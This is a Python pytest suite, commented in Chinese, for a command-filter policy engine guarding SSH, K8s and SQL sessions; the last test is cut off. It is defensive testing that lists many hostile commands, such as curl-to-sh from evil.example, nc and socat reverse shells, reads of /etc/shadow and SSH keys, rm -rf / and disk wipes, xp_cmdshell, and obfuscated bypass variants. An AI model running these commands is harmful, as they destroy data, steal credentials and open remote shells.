"""B-4（基线 S-03）：命令过滤对抗用例——规范化绕过、高危默认拒绝、fail-closed。

覆盖：大小写/空白/引号/转义/绝对路径/环境变量赋值前缀、命令串联（; 换行 && || | &）、
子 shell 与命令替换（$() 反引号 (...) { …; }）、sh -c / eval / env / xargs / sudo 剥壳、
base64 解码执行、通配符、动态命令名、Unicode 全角与零宽字符、空/畸形/超长/超复杂度输入、
SQL 高危、凭据文件读取、参数敏感命令、白名单/黑名单优先级与逐段判定，以及
SSH/K8s/PTY/SQL 共用的执行前守卫（CommandPolicyGuard）回归。
复审修复补充：行续接（backslash-newline）、ANSI-C 引用 $'…'、DB 客户端内联多语句 SQL、
子 shell/花括号组管道上下文、块设备重定向（>& / &> / loop/dm-/md/mapper/rdisk）、
systemctl 危险子命令对齐、SQL 注释/dollar-quoting/转义引号不误拒、复杂度码值统一。
复审三轮补充：移除 SQL 首词启发式（39 首词 × 管道/替换/换行/重定向不得伪装）、
sh -c 内层 ANSI-C 解码、多段组逐段继承管道上下文、psql \!/\i/\copy program 元命令、
mysql --system、psql -f/--file 与 sqlcmd -i 文件执行默认拒绝。
"""

from __future__ import annotations

import json
from typing import Any

import pytest

from app.connectors.command_policy import CommandPolicyGuard, InMemoryCommandAuditSink
from app.models.acl import (
    CommandFilterAclModel,
    CommandFilterAction,
    CommandGroupMatchType,
    CommandGroupModel,
)
from app.policy.command_normalization import (
    COMMAND_COMPLEXITY_LIMIT,
    COMMAND_EMPTY,
    COMMAND_PARSE_FAILED,
    COMMAND_TOO_LONG,
    MAX_COMMAND_LENGTH,
    analyze_command,
)
from app.policy.decision import PolicyDecisionService
from app.policy.schemas import (
    CommandDecisionRequest,
    CommandFilterEffect,
    ResourceRef,
    SubjectRef,
)

HIGH_RISK_DENY = "COMMAND_HIGH_RISK_DEFAULT_DENY"


def _group(
    group_id: str,
    patterns: list[str],
    *,
    match_type: CommandGroupMatchType = CommandGroupMatchType.COMMAND,
) -> CommandGroupModel:
    return CommandGroupModel(
        id=group_id,
        tenant_id="tenant-a",
        name=group_id,
        match_type=match_type,
        patterns_json=json.dumps(patterns),
        is_active=True,
    )


def _acl(
    acl_id: str,
    command_group_ids: list[str],
    *,
    action: CommandFilterAction = CommandFilterAction.REJECT,
    priority: int = 50,
    reviewers: list[str] | None = None,
) -> CommandFilterAclModel:
    return CommandFilterAclModel(
        id=acl_id,
        tenant_id="tenant-a",
        name=acl_id,
        priority=priority,
        action=action,
        reviewer_subject_ids_json=json.dumps(reviewers or []),
        subject_ids_json=json.dumps(["*"]),
        asset_ids_json=json.dumps(["*"]),
        account_ids_json=json.dumps(["*"]),
        command_group_ids_json=json.dumps(command_group_ids),
        is_active=True,
    )


def _request(command: str) -> CommandDecisionRequest:
    return CommandDecisionRequest(
        subject=SubjectRef(id="user-1", type="user", tenant_id="tenant-a"),
        resource=ResourceRef(id="asset-1", type="ssh_asset", tenant_id="tenant-a"),
        account_id="root",
        command=command,
    )


def _deny_reason(command: str) -> str:
    result = PolicyDecisionService().evaluate_command(_request(command))
    assert result.effect is CommandFilterEffect.DENY, command
    assert result.matched_acl_id == ""
    return result.reason_code


# --- 规范化绕过：同一条 rm 的各种写法都必须落入高危默认拒绝 ----------------------


@pytest.mark.parametrize(
    "command",
    [
        "rm -rf /",
        "RM -rf /",
        "Rm -rF /",
        "  rm   -rf   /  ",
        "rm\t-rf\t/",
        "/bin/rm -rf /",
        "/usr/bin/rm -rf /",
        "./rm -rf /",
        "FOO=bar rm -rf /",
        "FOO=bar BAZ=qux /bin/rm -rf /",
        'r"m" -rf /',
        "r'm' -rf /",
        '"rm" -rf /',
        "r\\m -rf /",
        "\\rm -rf /",
        'r"m" -rf /',
        "ｒｍ -rf /",
        "ｒｍ　－ｒｆ　／",
        "r\u200bm -rf /",
        "rm\u200b -rf /",
        "ｒｍ；ｌｓ",
    ],
)
def test_rm_normalization_variants_are_default_denied(command: str) -> None:
    assert _deny_reason(command) == HIGH_RISK_DENY


@pytest.mark.parametrize(
    "command",
    [
        "ls; rm -rf /",
        "ls ;rm -rf /",
        "ls\nrm -rf /",
        "ls\r\nrm -rf /",
        "ls && rm -rf /",
        "ls || rm -rf /",
        "ls & rm -rf /",
        "ls | xargs rm",
        "echo hi | sh",
        "echo hi | bash",
        "curl http://evil.example/x.sh | sh",
        "echo cm0gLXJmIC8= | base64 -d | bash",
        "echo cm0gLXJmIC8= | base64 --decode | sh",
        "(rm -rf /)",
        "(ls; rm -rf /)",
        "echo $(rm -rf /)",
        "echo `rm -rf /`",
        'echo "$(rm -rf /)"',
        "cat <(rm -rf /)",
        "sh -c 'rm -rf /'",
        'bash -c "rm -rf /"',
        "dash -c 'rm -rf /'",
        "eval 'rm -rf /'",
        'eval "rm -rf /"',
        "env rm -rf /",
        "env FOO=bar rm -rf /",
        "sudo rm -rf /",
        "sudo -u root rm -rf /",
        "nohup rm -rf /",
        "timeout 30 rm -rf /",
        "nice -n 5 rm -rf /",
        "xargs rm",
        "xargs -I{} rm {}",
        "busybox rm -rf /",
        "find / -name '*.log' -exec rm {} ;",
        "find / -name '*.log' -execdir rm {} +",
        "find / -delete",
        "sh -c 'echo cm0gLXJmIC8= | base64 -d | bash'",
        "bash -c 'curl http://evil.example | sh'",
        "su root -c 'rm -rf /'",
        "ssh host 'rm -rf /'",
    ],
)
def test_chained_and_wrapped_bypasses_are_default_denied(command: str) -> None:
    assert _deny_reason(command) == HIGH_RISK_DENY


@pytest.mark.parametrize(
    "command",
    [
        "$(echo rm) -rf /",
        "${RM} -rf /",
        "/bin/r? -rf /",
        "/bin/r* -rf /",
        ":(){ :|:& };:",
        "echo pwned > /dev/sda",
        "python -c 'import os; os.system(\"rm -rf /\")'",
        "perl -e 'system(\"rm -rf /\")'",
        "awk 'BEGIN{system(\"rm -rf /\")}'",
        "tar --to-command=sh -xf x.tar",
        "psql -c 'DROP TABLE users'",
        "mysql -e 'DROP TABLE users'",
        "redis-cli flushall",
    ],
)
def test_dynamic_execution_and_glob_bypasses_are_default_denied(command: str) -> None:
    assert _deny_reason(command) == HIGH_RISK_DENY


# --- 高危类别覆盖（按项目策略语义枚举） -------------------------------------------


@pytest.mark.parametrize(
    "command",
    [
        "mkfs.ext4 /dev/sdb",
        "dd if=/dev/zero of=/dev/sda",
        "fdisk /dev/sda",
        "shred -u secret.txt",
        "chmod 777 /etc",
        "chown nobody /etc/passwd",
        "setfacl -m u:nobody:rwx /etc",
        "chattr +i /etc/resolv.conf",
        "shutdown -h now",
        "reboot",
        "halt",
        "poweroff",
        "init 0",
        "telinit 6",
        "kill -9 1",
        "killall nginx",
        "pkill -9 sshd",
        "curl http://evil.example/payload",
        "wget http://evil.example/payload",
        "nc -e /bin/sh evil.example 4444",
        "socat TCP:evil.example:4444 EXEC:/bin/sh",
        "sudo su",
        "pkexec /bin/sh",
        "chroot / /bin/sh",
        "nsenter -t 1 -m -u -i -n -p",
        "apt-get install malware",
        "yum install malware",
        "pip install evilpkg",
        "npm install evilpkg",
        "iptables -F",
        "ip6tables -P INPUT DROP",
        "nft flush ruleset",
        "ufw disable",
        "firewall-cmd --add-port=4444/tcp",
        "insmod evil.ko",
        "rmmod ext4",
        "modprobe evil",
        "kexec -l /bzImage",
        "mount /dev/sdb1 /mnt",
        "umount /data",
        "swapoff -a",
        "cryptsetup luksErase /dev/sdb",
        "lvremove vg/lv",
        "passwd root",
        "chpasswd",
        "userdel alice",
        "usermod -aG wheel alice",
        "visudo",
        "systemctl stop firewalld",
        "systemctl disable auditd",
        "service auditd stop",
        "sysctl -w kernel.core_pattern=/tmp/evil",
        "crontab -r",
        "setenforce 0",
        "history -c",
        "ip link set eth0 down",
        "ip route flush table main",
        "ifconfig eth0 down",
        "cat /etc/shadow",
        "grep root /etc/gshadow",
        "less /root/.ssh/id_rsa",
        "cat ~/.ssh/id_ed25519",
        "cp /home/deploy/.aws/credentials /tmp/x",
        "cat /etc/sh*",
        "eval rm x",
        "source /tmp/evil.sh",
        "vssadmin delete shadows /all",
        "wbadmin delete catalog",
        "bcdedit /set safeboot minimal",
        "reg delete HKLM\\Software /f",
        "net user hacker P@ss /add",
    ],
)
def test_high_risk_categories_are_default_denied(command: str) -> None:
    assert _deny_reason(command) == HIGH_RISK_DENY


# --- SQL 高危（数据库代理与 shell 共用同一判定入口） ------------------------------


@pytest.mark.parametrize(
    "command",
    [
        "DROP TABLE users",
        "drop database prod",
        "TRUNCATE TABLE audit_events",
        "DELETE FROM users",
        "GRANT ALL ON *.* TO 'hacker'@'%'",
        "REVOKE ALL ON prod FROM deploy",
        "UPDATE users SET is_admin=1",
        "ALTER USER postgres PASSWORD 'x'",
        "CREATE ROLE hacker LOGIN",
        "COPY cmd_exec FROM PROGRAM 'rm -rf /'",
        "EXEC xp_cmdshell 'whoami'",
        "SELECT xp_cmdshell('whoami')",
        "SELECT pg_read_file('/etc/shadow')",
        "SELECT lo_import('/etc/shadow')",
        "/* comment */ DROP TABLE users",
        "-- comment\nDROP TABLE users",
    ],
)
def test_sql_high_risk_is_default_denied(command: str) -> None:
    assert _deny_reason(command) == HIGH_RISK_DENY


@pytest.mark.parametrize(
    "command",
    [
        "SELECT 1",
        "select * from users where id=1",
        "UPDATE users SET name='x' WHERE id=1",
        "INSERT INTO t VALUES (1)",
        "echo drop table",
        "grep delete app.log",
        "cat /etc/passwd",
        "cat id_rsa.pub",
        "ls -la",
        "uptime",
        "whoami",
        "systemctl status nginx",
        "service nginx status",
        "init q",
        "sysctl -a",
        "crontab -l",
        "ip addr show",
        "ifconfig -a",
        "charmander --help",
        "tail -f /var/log/syslog",
    ],
)
def test_benign_commands_still_allow_by_default(command: str) -> None:
    result = PolicyDecisionService().evaluate_command(_request(command))
    assert result.effect is CommandFilterEffect.ALLOW, command
    assert result.reason_code == "COMMAND_ACCEPTED_BY_DEFAULT"


# --- fail-closed：空 / 畸形 / 超长 / 超复杂度 -------------------------------------


@pytest.mark.parametrize(
    ("command", "reason"),
    [
        ("", COMMAND_EMPTY),
        ("   \t ", COMMAND_EMPTY),
        ("echo 'unbalanced", COMMAND_PARSE_FAILED),
        ('echo "unbalanced', COMMAND_PARSE_FAILED),
        ("echo `unbalanced", COMMAND_PARSE_FAILED),
        ("echo $(unbalanced", COMMAND_PARSE_FAILED),
        ("(rm x", COMMAND_PARSE_FAILED),
        ("echo \x00 rm", COMMAND_PARSE_FAILED),
        ("a" * (MAX_COMMAND_LENGTH + 1), COMMAND_TOO_LONG),
        ("$(" * 12 + "ls" + ")" * 12, COMMAND_COMPLEXITY_LIMIT),
        ("sh -c '" + ";".join(["ls"] * 200) + "'", COMMAND_COMPLEXITY_LIMIT),
        (";".join(["ls"] * 200), COMMAND_COMPLEXITY_LIMIT),
    ],
)
def test_malformed_input_is_fail_closed(command: str, reason: str) -> None:
    assert _deny_reason(command) == reason


def test_analyze_command_never_raises_on_adversarial_input() -> None:
    for command in (
        "$(" * 50,
        "'" * 100,
        "`" * 99,
        "((((((((((ls))))))))))",
        "\u200b" * 10,
        "ｒｍ" * 3000,
        "a\x00b",
        "ls |" + "sh |" * 300,
    ):
        analysis = analyze_command(command)
        assert analysis.failure_reason or analysis.segments


# --- 白名单 / 黑名单 / 优先级 / 逐段语义 ------------------------------------------


def test_explicit_accept_acl_whitelists_high_risk_command() -> None:
    service = PolicyDecisionService(
        command_filter_acls=[_acl("acl-allow", ["grp-rm"], action=CommandFilterAction.ACCEPT)],
        command_groups=[_group("grp-rm", ["rm"])],
    )
    result = service.evaluate_command(_request("rm -rf /data"))
    assert result.effect is CommandFilterEffect.ALLOW
    assert result.reason_code == "COMMAND_ACCEPT"
    assert result.matched_acl_id == "acl-allow"


def test_reject_priority_still_beats_accept_for_high_risk() -> None:
    service = PolicyDecisionService(
        command_filter_acls=[
            _acl("acl-allow", ["grp-rm"], action=CommandFilterAction.ACCEPT, priority=80),
            _acl("acl-deny", ["grp-rm"], action=CommandFilterAction.REJECT, priority=10),
        ],
        command_groups=[_group("grp-rm", ["rm"])],
    )
    result = service.evaluate_command(_request("rm -rf /data"))
    assert result.effect is CommandFilterEffect.DENY
    assert result.reason_code == "COMMAND_REJECT"
    assert result.matched_acl_id == "acl-deny"


def test_accept_on_benign_segment_does_not_whitelist_high_risk_segment() -> None:
    service = PolicyDecisionService(
        command_filter_acls=[_acl("acl-ls", ["grp-ls"], action=CommandFilterAction.ACCEPT)],
        command_groups=[_group("grp-ls", ["ls"])],
    )
    result = service.evaluate_command(_request("ls; rm -rf /"))
    assert result.effect is CommandFilterEffect.DENY
    assert result.reason_code == HIGH_RISK_DENY


def test_review_acl_takes_precedence_over_builtin_deny() -> None:
    service = PolicyDecisionService(
        command_filter_acls=[
            _acl(
                "acl-review",
                ["grp-rm"],
                action=CommandFilterAction.REVIEW,
                reviewers=["mgr-1"],
            )
        ],
        command_groups=[_group("grp-rm", ["rm"])],
    )
    result = service.evaluate_command(_request("rm -rf /data"))
    assert result.effect is CommandFilterEffect.REVIEW
    assert result.reviewer_subject_ids == ["mgr-1"]
    assert result.matched_acl_id == "acl-review"


def test_warning_acl_on_high_risk_is_explicit_policy_allow() -> None:
    service = PolicyDecisionService(
        command_filter_acls=[
            _acl("acl-warn", ["grp-rm"], action=CommandFilterAction.WARNING)
        ],
        command_groups=[_group("grp-rm", ["rm"])],
    )
    result = service.evaluate_command(_request("rm file"))
    assert result.effect is CommandFilterEffect.ALLOW
    assert result.obligations == {"warn": True}


def test_deny_segment_beats_review_segment() -> None:
    service = PolicyDecisionService(
        command_filter_acls=[
            _acl("acl-review", ["grp-drop"], action=CommandFilterAction.REVIEW)
        ],
        command_groups=[
            _group("grp-drop", ["drop"], match_type=CommandGroupMatchType.REGEX)
        ],
    )
    result = service.evaluate_command(_request("drop table t; rm -rf /"))
    assert result.effect is CommandFilterEffect.DENY
    assert result.reason_code == HIGH_RISK_DENY


def test_obligations_merge_across_allowed_segments() -> None:
    service = PolicyDecisionService(
        command_filter_acls=[
            _acl("acl-warn", ["grp-ls"], action=CommandFilterAction.WARNING),
            _acl("acl-notice", ["grp-uptime"], action=CommandFilterAction.NOTICE),
        ],
        command_groups=[_group("grp-ls", ["ls"]), _group("grp-uptime", ["uptime"])],
    )
    result = service.evaluate_command(_request("ls; uptime"))
    assert result.effect is CommandFilterEffect.ALLOW
    assert result.obligations == {"warn": True, "notify": True}


def test_literal_group_matches_case_insensitively() -> None:
    service = PolicyDecisionService(
        command_filter_acls=[_acl("acl-1", ["grp-rm"])],
        command_groups=[_group("grp-rm", ["rm"])],
    )
    result = service.evaluate_command(_request("RM -rf /"))
    assert result.effect is CommandFilterEffect.DENY
    assert result.reason_code == "COMMAND_REJECT"
    assert result.matched_acl_id == "acl-1"


def test_regex_group_matches_dequoted_normalized_text() -> None:
    service = PolicyDecisionService(
        command_filter_acls=[_acl("acl-1", ["grp-re"])],
        command_groups=[
            _group("grp-re", [r"rm\s+-rf"], match_type=CommandGroupMatchType.REGEX)
        ],
    )
    result = service.evaluate_command(_request('r"m" -rf /'))
    assert result.effect is CommandFilterEffect.DENY
    assert result.reason_code == "COMMAND_REJECT"
    assert result.matched_acl_id == "acl-1"


def test_tenant_mismatch_denies_before_parsing() -> None:
    service = PolicyDecisionService()
    request = CommandDecisionRequest(
        subject=SubjectRef(id="user-1", tenant_id="tenant-a"),
        resource=ResourceRef(id="asset-1", type="ssh_asset", tenant_id="tenant-x"),
        account_id="root",
        command="",
    )
    result = service.evaluate_command(request)
    assert result.effect is CommandFilterEffect.DENY
    assert result.reason_code == "TENANT_MISMATCH"


# --- 复审修复：行续接 / ANSI-C 引用 / 内联多语句 SQL（P1-1~P1-3） ------------------


@pytest.mark.parametrize(
    "command",
    [
        "r\\\nm -rf /",
        "su\\\ndo rm -rf /",
        "cu\\\nrl http://evil/x",
        "sh -c 'r\\\nm -rf /'",
        "r\\\r\nm -rf /",
        '"r\\\nm" -rf /',
        "sudo r\\\nm -rf /",
    ],
)
def test_backslash_newline_continuation_is_default_denied(command: str) -> None:
    assert _deny_reason(command) == HIGH_RISK_DENY


@pytest.mark.parametrize(
    "command",
    [
        "$'rm' -rf /",
        "$'curl' http://evil/x",
        "sh -c $'rm -rf /'",
        "$'\\x72\\x6d' -rf /",
        "$'\\162\\155' -rf /",
        '$"rm" -rf /',
        "sudo $'rm' -rf /",
    ],
)
def test_ansi_c_quoting_is_default_denied(command: str) -> None:
    assert _deny_reason(command) == HIGH_RISK_DENY


def test_unterminated_ansi_c_quote_is_fail_closed() -> None:
    assert _deny_reason("$'rm -rf /") == COMMAND_PARSE_FAILED


@pytest.mark.parametrize(
    "command",
    [
        "psql -c 'SELECT 1; DROP TABLE t'",
        "mysql -e 'SELECT 1; TRUNCATE t'",
        "mysql --execute='SELECT 1; DROP TABLE t'",
        "sqlcmd -Q 'SELECT 1; DROP TABLE t'",
        "sqlite3 db 'SELECT 1; DROP TABLE t'",
        "psql --command 'SELECT 1; DROP TABLE t'",
        "mysql -e'SELECT 1; DROP TABLE t'",
        "psql -c 'SELECT 1; DELETE FROM t'",
        "mariadb -e 'SELECT 1; GRANT ALL ON *.* TO x'",
    ],
)
def test_db_client_inline_multi_statement_sql_is_default_denied(command: str) -> None:
    assert _deny_reason(command) == HIGH_RISK_DENY


@pytest.mark.parametrize(
    "command",
    ["psql -c 'SELECT 1'", "mysql -e 'SELECT 1; SELECT 2'", "sqlite3 db 'SELECT 1'"],
)
def test_db_client_inline_benign_sql_still_allows(command: str) -> None:
    result = PolicyDecisionService().evaluate_command(_request(command))
    assert result.effect is CommandFilterEffect.ALLOW, command


# --- 复审修复：子 shell / 花括号组管道上下文（P2-1） ------------------------------


@pytest.mark.parametrize(
    "command",
    [
        "cat /tmp/x | (sh)",
        "cat /tmp/x | { sh; }",
        "{ rm -rf /; }",
        "{ ls; rm x; }",
        "echo x | (bash)",
        "echo x | { bash; }",
        "(rm -rf /)",
    ],
)
def test_subshell_and_brace_group_bypasses_are_default_denied(command: str) -> None:
    assert _deny_reason(command) == HIGH_RISK_DENY


def test_benign_brace_group_still_allows() -> None:
    result = PolicyDecisionService().evaluate_command(_request("{ ls; uptime; }"))
    assert result.effect is CommandFilterEffect.ALLOW


# --- 复审修复：块设备重定向覆盖与 >& / &>（P2-2） ---------------------------------


@pytest.mark.parametrize(
    "command",
    [
        "echo x >& /dev/sda",
        "cat /dev/zero > /dev/loop0",
        "echo x > /dev/dm-0",
        "echo x > /dev/md0",
        "echo x > /dev/mapper/vg0-lv0",
        "echo x > /dev/rdisk0s1",
        "echo x &> /dev/sda",
        "echo x >& /dev/loop0",
        "echo x >> /dev/nvme0n1",
    ],
)
def test_device_redirect_variants_are_default_denied(command: str) -> None:
    assert _deny_reason(command) == HIGH_RISK_DENY


@pytest.mark.parametrize("command", ["echo x > /tmp/file", "ls >&2", "echo hi 2>&1"])
def test_benign_redirects_still_allow(command: str) -> None:
    result = PolicyDecisionService().evaluate_command(_request(command))
    assert result.effect is CommandFilterEffect.ALLOW, command


# --- 复审修复：systemctl 危险子命令与 service 对齐（P2-3） ------------------------


@pytest.mark.parametrize(
    "subcommand",
    ["restart", "reload", "reload-or-restart", "try-restart", "kill", "enable", "edit"],
)
def test_systemctl_dangerous_subcommands_are_default_denied(subcommand: str) -> None:
    assert _deny_reason(f"systemctl {subcommand} nginx") == HIGH_RISK_DENY


@pytest.mark.parametrize("subcommand", ["status", "list-units", "cat", "show"])
def test_systemctl_readonly_subcommands_still_allow(subcommand: str) -> None:
    result = PolicyDecisionService().evaluate_command(
        _request(f"systemctl {subcommand} nginx")
    )
    assert result.effect is CommandFilterEffect.ALLOW


# --- 复审修复：SQL 注释 / dollar-quoting / 转义引号不误拒（P2-4） ------------------


@pytest.mark.parametrize(
    "command",
    [
        "SELECT 1 -- don't do this",
        "SELECT 1 /* don't */",
        "SELECT $$it's$$",
        "SELECT $tag$it's$tag$",
        "SELECT 'a\\'b'",
        "SELECT 'it''s'",
        'SELECT "a""b"',
        "SELECT `col` FROM t",
        "SELECT 1 /* nested /* comment */ still fine */",
    ],
)
def test_legitimate_sql_quoting_is_not_false_rejected(command: str) -> None:
    # SQL 豁免只适用于显式 DB 协议路由（复审 P1-N1 后无首词启发式）。
    result = PolicyDecisionService().evaluate_command(_sql_request(command, "postgresql"))
    assert result.effect is CommandFilterEffect.ALLOW, command
    assert result.reason_code == "COMMAND_ACCEPTED_BY_DEFAULT"


@pytest.mark.parametrize(
    "command",
    [
        "SELECT 1; DROP TABLE t",
        "SELECT $$;$$; DROP TABLE t",
        "SELECT 1 -- don't\n; DROP TABLE t",
        "SELECT 1 /* ; */; DROP TABLE t",
        "SELECT 'a;b'; DROP TABLE t",
        "SELECT 1; rm -rf /",
    ],
)
def test_sql_multi_statement_with_quoting_is_still_denied(command: str) -> None:
    result = PolicyDecisionService().evaluate_command(_sql_request(command, "postgresql"))
    assert result.effect is CommandFilterEffect.DENY, command
    assert result.reason_code == HIGH_RISK_DENY


def test_unterminated_sql_quote_is_fail_closed() -> None:
    for command in ("SELECT 'abc", "SELECT $$abc", "SELECT 1 /* abc"):
        result = PolicyDecisionService().evaluate_command(_sql_request(command, "postgresql"))
        assert result.effect is CommandFilterEffect.DENY, command
        assert result.reason_code == COMMAND_PARSE_FAILED


def test_shell_path_does_not_apply_sql_quoting_exemptions() -> None:
    # SSH/K8s 路径始终走 shell 规范化：SQL 样式的未闭合引号按解析失败 fail-closed，
    # 不因首词是 SQL 关键词而豁免（复审 P1-N1）。
    result = PolicyDecisionService().evaluate_command(_request("SELECT 1 -- don't"))
    assert result.effect is CommandFilterEffect.DENY
    assert result.reason_code == COMMAND_PARSE_FAILED


def _sql_request(command: str, protocol: str) -> CommandDecisionRequest:
    return CommandDecisionRequest(
        subject=SubjectRef(id="user-1", type="user", tenant_id="tenant-a"),
        resource=ResourceRef(id="asset-1", type="db_asset", tenant_id="tenant-a"),
        account_id="root",
        command=command,
        context={"protocol": protocol},
    )


@pytest.mark.parametrize("protocol", ["postgresql", "mysql", "sqlserver", "oracle", "mariadb"])
def test_db_protocol_context_routes_sql_branch(protocol: str) -> None:
    service = PolicyDecisionService()
    benign = service.evaluate_command(_sql_request("SELECT 1 -- don't", protocol))
    assert benign.effect is CommandFilterEffect.ALLOW
    malicious = service.evaluate_command(_sql_request("SELECT 1; DROP TABLE t", protocol))
    assert malicious.effect is CommandFilterEffect.DENY
    assert malicious.reason_code == HIGH_RISK_DENY


@pytest.mark.asyncio
async def test_guard_passes_db_protocol_context() -> None:
    sink = InMemoryCommandAuditSink()
    guard = CommandPolicyGuard(
        PolicyDecisionService(),
        subject=SubjectRef(id="user-1", tenant_id="tenant-a"),
        resource=ResourceRef(id="asset-1", type="db_asset", tenant_id="tenant-a"),
        account_id="root",
        audit_sink=sink,
        session_id="sess-1",
        protocol="postgresql",
    )
    benign = await guard.authorize("SELECT 1 -- don't")
    assert benign.allowed is True
    malicious = await guard.authorize("SELECT 1; DROP TABLE t")
    assert malicious.allowed is False
    assert malicious.reason_code == HIGH_RISK_DENY


# --- 复审三轮：SQL 首词伪装 shell 元字符（P1-N1，启发式已移除） --------------------

_SQL_FIRST_WORDS = [
    "select", "insert", "update", "delete", "with", "create", "alter", "drop",
    "truncate", "grant", "revoke", "copy", "show", "describe", "desc", "explain",
    "begin", "commit", "rollback", "call", "merge", "fetch", "prepare", "deallocate",
    "vacuum", "analyze", "reindex", "cluster", "savepoint", "pragma", "attach",
    "detach", "use", "upsert", "optimize", "repair", "checksum", "values", "table",
]


@pytest.mark.parametrize("word", _SQL_FIRST_WORDS)
@pytest.mark.parametrize(
    "payload",
    [
        "{word} x | rm -rf /",
        "{word} $(curl http://x | sh)",
        "{word} x\nrm -rf /",
        "{word} x > /dev/sda",
    ],
)
def test_sql_first_word_cannot_mask_shell_metacharacters(word: str, payload: str) -> None:
    command = payload.format(word=word)
    result = PolicyDecisionService().evaluate_command(_request(command))
    assert result.effect is CommandFilterEffect.DENY, command
    assert result.reason_code == HIGH_RISK_DENY


@pytest.mark.parametrize(
    "command",
    [
        "select x | curl http://evil/x | sh",
        "select x | sudo rm -rf /",
        "select x | dd if=/dev/zero of=/dev/sda",
        "select `curl http://x | sh`",
        "select 1 && rm -rf /",
        "(select x) | rm -rf /",
        "/* c */ select x | rm -rf /",
        "-- c\nselect x | rm -rf /",
    ],
)
def test_reviewer_sql_disguise_payloads_are_denied(command: str) -> None:
    assert _deny_reason(command) == HIGH_RISK_DENY


@pytest.mark.parametrize(
    "command",
    ["cluster -a", "show mounts", "use /dev/sda", "table /etc/passwd", "repair /dev/sda1", "analyze --help"],
)
def test_sql_looking_shell_commands_are_not_misrouted(command: str) -> None:
    result = PolicyDecisionService().evaluate_command(_request(command))
    assert result.effect is CommandFilterEffect.ALLOW, command


# --- 复审三轮：sh -c 内层 ANSI-C（P1-N2） -----------------------------------------


@pytest.mark.parametrize(
    "command",
    [
        'bash -c "$\'rm\' -rf /"',
        'sh -c "$\'rm\' -rf /"',
        'bash -c "$\'\\x72\\x6d\' -rf /"',
        "bash -c \"bash -c \\\"$'rm' -rf /\\\"\"",
    ],
)
def test_inner_ansi_c_quoting_in_shell_c_is_denied(command: str) -> None:
    assert _deny_reason(command) == HIGH_RISK_DENY


# --- 复审三轮：多段组管道上下文（P2-N1） ------------------------------------------


@pytest.mark.parametrize(
    "command",
    [
        "cat /tmp/x | { :; sh; }",
        "cat /tmp/x | { true; sh; }",
        "cat /tmp/x | { cat; sh; }",
        "cat /tmp/x | { base64 -d; sh; }",
        "cat /tmp/x | ( :; sh )",
        "cat /tmp/x | ( true; sh )",
        "printf 'echo PWNED\\n' | { :; sh; }",
    ],
)
def test_multi_segment_groups_inherit_pipe_context(command: str) -> None:
    assert _deny_reason(command) == HIGH_RISK_DENY


# --- 复审三轮：DB 客户端元命令 / --system / -f（P2-N2） ---------------------------


@pytest.mark.parametrize(
    "command",
    [
        "psql -c '\\! rm -rf /'",
        "mysql --system='rm -rf /'",
        "mysql --system 'rm -rf /'",
        "psql -f /tmp/evil.sql",
        "psql --file=/tmp/evil.sql",
        "sqlcmd -i /tmp/evil.sql",
        "psql -c '\\i /tmp/evil.sql'",
        "psql -c '\\ir /tmp/evil.sql'",
        "mysql -e 'source /tmp/evil.sql'",
        "mysql -e '\\. /tmp/evil.sql'",
        "psql -c '\\copy t from program \\'rm -rf /\\''",
    ],
)
def test_db_client_meta_commands_and_files_are_denied(command: str) -> None:
    result = PolicyDecisionService().evaluate_command(_request(command))
    assert result.effect is CommandFilterEffect.DENY, command


def test_mysql_force_flag_is_not_file_flag() -> None:
    # mysql -f 是 --force（出错继续），不是文件参数，不应误拒。
    result = PolicyDecisionService().evaluate_command(_request("mysql -f -e 'SELECT 1'"))
    assert result.effect is CommandFilterEffect.ALLOW


def test_unicode_homoglyph_is_documented_limitation() -> None:
    # 西里尔字母同形字（рм）不在 NFKC 归一范围内：这是已声明的纵深防御边界，
    # 真正管控依赖资产授权 / 最小权限 / 审计，而不是命令字符串过滤。
    result = PolicyDecisionService().evaluate_command(_request("рм -rf /"))
    assert result.effect is CommandFilterEffect.ALLOW


# --- 执行前守卫回归：SSH / K8s / PTY / SQL 共用 CommandPolicyGuard ----------------


def _guard(policy: Any = None) -> tuple[CommandPolicyGuard, InMemoryCommandAuditSink]:
    sink = InMemoryCommandAuditSink()
    guard = CommandPolicyGuard(
        policy or PolicyDecisionService(),
        subject=SubjectRef(id="user-1", tenant_id="tenant-a"),
        resource=ResourceRef(id="asset-1", type="ssh", tenant_id="tenant-a"),
        account_id="root",
        audit_sink=sink,
        session_id="sess-1",
    )
    return guard, sink


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "command",
    [
        "rm -rf /",  # SSH exec / PTY 行
        "sudo rm -rf /",
        "echo hi | sh",
        "DROP TABLE users",  # SQL 代理整句
        "ls; rm -rf /",
        "",  # 空输入 fail-closed
    ],
)
async def test_guard_blocks_high_risk_before_remote_and_audits(command: str) -> None:
    guard, sink = _guard()
    decision = await guard.authorize(command)
    assert decision.allowed is False
    assert decision.reason_code in (HIGH_RISK_DENY, COMMAND_EMPTY)
    assert len(sink.events) == 1
    assert sink.events[0]["command_sha256"]
    if command:
        assert command not in str(sink.events[0])


@pytest.mark.asyncio
async def test_guard_allows_benign_and_review_grant_overrides_builtin_deny() -> None:
    class _Broker:
        def __init__(self) -> None:
            self.granted: set[str] = set()

        async def consume_allow(self, *, command: str, **_kwargs: Any) -> bool:
            return command in self.granted

        async def open_or_reuse_ticket(self, **_kwargs: Any) -> str:
            return "wf-1"

    broker = _Broker()
    guard, sink = _guard()
    guard._review_broker = broker

    benign = await guard.authorize("ls -la")
    assert benign.allowed is True

    denied = await guard.authorize("rm -rf /data")
    assert denied.allowed is False
    assert denied.reason_code == HIGH_RISK_DENY

    # 已审批的一次性放行（command_review grant）优先于内置默认拒绝。
    broker.granted.add("rm -rf /data")
    granted = await guard.authorize("rm -rf /data")
    assert granted.allowed is True
    assert granted.reason_code == "COMMAND_REVIEW_GRANT_CONSUMED"

    # grant 只覆盖被审批的那条命令，不泛化到其它高危命令。
    other = await guard.authorize("rm -rf /other")
    assert other.allowed is False


@pytest.mark.asyncio
async def test_guard_review_acl_opens_ticket_instead_of_builtin_deny() -> None:
    class _Broker:
        def __init__(self) -> None:
            self.tickets: list[str] = []

        async def consume_allow(self, **_kwargs: Any) -> bool:
            return False

        async def open_or_reuse_ticket(self, *, command: str, **_kwargs: Any) -> str:
            self.tickets.append(command)
            return "wf-42"

    broker = _Broker()
    service = PolicyDecisionService(
        command_filter_acls=[
            _acl("acl-review", ["grp-rm"], action=CommandFilterAction.REVIEW, reviewers=["m1"])
        ],
        command_groups=[_group("grp-rm", ["rm"])],
    )
    guard, sink = _guard(service)
